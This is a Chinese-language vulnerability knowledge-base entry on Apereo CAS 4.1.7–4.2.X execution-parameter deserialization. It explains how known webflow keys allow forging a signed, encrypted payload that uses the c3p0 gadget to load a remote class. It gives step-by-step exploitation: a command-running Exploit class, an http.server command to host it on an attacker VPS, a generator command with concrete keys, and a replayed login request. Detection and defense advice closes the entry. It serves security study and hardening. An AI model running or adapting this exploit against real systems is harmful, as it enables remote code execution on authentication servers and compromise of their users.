---
id: web-java-component-apereo-cas42-execution-jws-c3p0-remote-class-rce
title: Apereo CAS 4.1.7~4.2.X execution 反序列化：webflow 加密/签名密钥已知时构造 JWS 状态，c3p0 远程类加载执行命令
type: scenario
domain: web
path: web/java/component
technique: apereo-cas42-execution-jws-c3p0-remote-class-rce
tags:
- java
- apereo-cas
- deserialization
- execution
- jws
- hs512
- aes
- c3p0
- remote-class-loading
- rce
cve: []
severity: critical
confidence: high
affected_versions: Apereo CAS 4.1.7~4.2.X（原文标记）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1229
  verified_at: '2026-12-14T07:40:19+08:00'
  notes: 已对照原文与全部7张图片(含2张GIF首帧)核对；execution处理链、CasWebflowCipherBean/BinaryCipherExecutor签名+解密、EncryptedTranscoder readObject sink、cas.properties密钥(图04)、c3p0-0.9.5.2依赖(图05)、Exploit.class远程加载(图06)均一致；affected_versions按原文小节4.1.7~4.2.X设置正确；JWS HS512由PoC令牌头佐证
url: /docs/web/java/component/web-java-component-apereo-cas42-execution-jws-c3p0-remote-class-rce/
draft: false
kb_aliases:
- Apereo CAS 4.2 反序列化
- CAS execution JWS 伪造
- CasWebflowCipherBean 反序列化
- BinaryCipherExecutor execution
- webflow.encryption.key 默认密钥
- c3p0 远程类加载 gadget
- apereocas42.jar 利用
---

## 一句话结论

Apereo CAS 4.1.7~4.2.X 的 `execution` 参数在服务端经 `CasWebflowCipherBean → WebflowCipherExecutor → BinaryCipherExecutor` 做 HMAC-SHA512 签名校验与 AES 解密后，仍会被 `ObjectInputStream.readObject()` 反序列化；当 `webflow.encryption.key` 与 `webflow.signing.key` 为默认/已知值时，攻击者可用这两个密钥把带 c3p0 远程类加载 gadget 的序列化对象加密签名成 `<uuid>_<base64>` 提交，服务端反序列化时 c3p0 从攻击者 HTTP 服务拉取并实例化 Exploit.class，实现命令执行。

## 原理

- **execution 处理链**：CAS 把 Web Flow 对话状态作为客户端状态放在 `execution` 参数中。`ClientFlowExecutionKey.parse` 按 `_` 切分，把第二部分 Base64 解码（原文调试截图可见 `CodecUtil.b64(tokens[1])`）。
- **4.2.x 的解密实现**：`org.jasig.cas.web.flow.CasWebflowCipherBean.decrypt` 委托给 `WebflowCipherExecutor.decode`，后者继承 `BinaryCipherExecutor`：先 `verifySignature(value)` 校验 HMAC 签名，再用 `AesCipherService` 以 `webflow.encryption.key` 做 AES 解密。密钥由 `@Value("${webflow.encryption.key:}")`、`@Value("${webflow.signing.key:}")` 注入，算法由 `${webflow.secretkey.alg:AES}` 指定。
- **反序列化 sink**：解密后的字节仍交给 `EncryptedTranscoder.decode` 的 `GZIPInputStream → ObjectInputStream.readObject()` 路径（与 4.1.x 相同），因此 `readObject` 是最终 sink；区别只在加密/签名层从 jar 内置 keystore 换成了 `cas.properties` 中的 webflow 密钥。
- **密钥是前提**：签名校验使攻击者无法像旧格式那样只伪造密文；只有拿到 `webflow.encryption.key` 与 `webflow.signing.key`（默认值、部署时写入配置、或从堆转储等泄露）才能生成合法 `execution`。
- **c3p0 gadget**：CAS 4.2.7 的 `WEB-INF/lib` 默认带 `c3p0-0.9.5.2.jar`（原文截图），c3p0 的 Reference/JNDI 相关类在反序列化路径中会按攻击者提供的 URL 远程加载类并实例化；原文生成器以 `C3P0 http://vps:60006/:Exploit` 为参数生成 payload，服务端日志可见 `GET /Exploit.class 200`，类的构造方法随即执行命令。
- **为什么成立**：execution 是客户端可控状态，服务端必须反序列化它；一旦完整性密钥可知，攻击者就恢复了"任意序列化对象注入"的能力，而依赖树中的 c3p0 提供了不依赖本地 ysoserial 链的远程类加载出口（目标可出网即可）。

## 触发条件

- Apereo CAS 4.1.7~4.2.X（原文以 4.2.7 复现）。
- 已知 `webflow.encryption.key` 与 `webflow.signing.key`（默认/配置泄露/堆转储等），足以生成合法签名与密文。
- CAS 依赖中存在可用的反序列化 gadget；原文环境为默认携带的 `c3p0-0.9.5.2.jar`，且目标能访问攻击者 HTTP 服务以加载远程类。
- `/cas/login` 等使用 Web Flow 的入口可访问，请求中的 `execution` 参数可被替换。

## 利用步骤

1. 获取 webflow 密钥：检查部署配置（`cas.properties` 的 `webflow.encryption.key`/`webflow.signing.key` 是否为默认/弱值）、或通过泄露途径获取。
2. 编写并编译 Exploit：

   ```java
   public class Exploit {
       public Exploit(){
           try {
               java.lang.Runtime.getRuntime().exec(new String[]{"cmd.exe","/C","calc.exe"});
           } catch(Exception e){ e.printStackTrace(); }
       }
       public static void main(String[] argv){ new Exploit(); }
   }
   ```

3. 在攻击机用 `python3 -m http.server 60006` 托管 Exploit.class。
4. 用 payload 生成器（原文 `apereocas42.jar`）按 4.2.x 的加密/签名逻辑生成 execution：

   ```text
   java -jar apereocas42.jar <webflow.encryption.key> <webflow.signing.key> C3P0 http://<vps>:60006/:Exploit
   ```

5. 抓取 CAS 登录请求，把 `execution` 参数替换为生成值（形如 `<uuid>_<base64>`），提交。
6. 服务端签名校验通过后 AES 解密并反序列化，c3p0 触发远程类加载；攻击机 HTTP 日志出现 `GET /Exploit.class`，目标执行 Exploit 构造方法中的命令。

## PoC

```text
# 生成 execution（密钥为原文复现环境中的值，实际按目标配置）
java -jar apereocas42.jar C4SBogp_badO82wC 8_G6JMTdkxiJ5rN0tqFrEOQj200VoxGrRzAp7bvjMFSGdA2IOzdFRsGv3m3GMNVmoSJ0O4miIBrYCHx_FWP4oQ C3P0 http://<vps>:60006/:Exploit

# 登录请求中替换
POST /cas/login HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded

username=...&password=...&execution=<uuid>_<base64>
```

说明：原文复现中修改 `cas.properties` 使 CAS 走 HTTP（`tgc.secure=0`、`warn.cookie.secure=0`）并设置 webflow 密钥；真实攻击中密钥来自默认/泄露值，不可假设任意部署都可利用。

## 变体与关联

- **变体（版本/加密层）**：4.1.6 及之前的旧格式使用 jar 内置 keystore 的 AES，无需签名，见 [[web-java-component-apereo-cas41-execution-encryptedtranscoder-deserialization-echo]]；未知密钥时对旧格式可用 padding oracle 伪造，见 [[web-java-component-apereo-cas4-execution-padding-oracle-version-forgery]]。
- **变体（密钥来源）**：CAS 5.3.16 可通过 `/status/heapdump` 从内存对象取出加密/签名密钥后伪造 execution，见 [[web-java-component-apereo-cas-heapdump-flow-execution-key-forgery]]。
- **变体（gadget）**：依赖树中存在其他 gadget（commons-collections 等）时可换用 ysoserial 链；c3p0 的优势是远程类加载，不必在本地生成完整利用链。
- 边界：密钥非默认且未泄露时签名无法伪造；目标不能出网或 c3p0 不在依赖中时远程类加载路径失效。

## 检测与防御

- **密钥管理**：部署时把 `webflow.encryption.key`/`webflow.signing.key` 改为强随机值并定期轮换，禁止使用默认/公开值；限制配置文件与堆转储的访问。
- **升级**：升级到不再对客户端 `execution` 做不安全反序列化的版本；对 Web Flow 状态启用安全的序列化过滤/白名单。
- **出网限制**：CAS 服务器限制出站 HTTP，阻断对陌生地址的 `.class`/jar 拉取；监控异常的类加载与 URLClassLoader 行为。
- **检测**：关注 `execution` 长度异常（JWS 密文远长于正常状态）、来源 IP 短时间内多次失败/成功登录；服务端出站 HTTP 请求与 `ObjectInputStream` 反序列化异常日志。
- **响应**：确认密钥泄露后立即轮换两把密钥并排查同源请求与远程类加载痕迹。
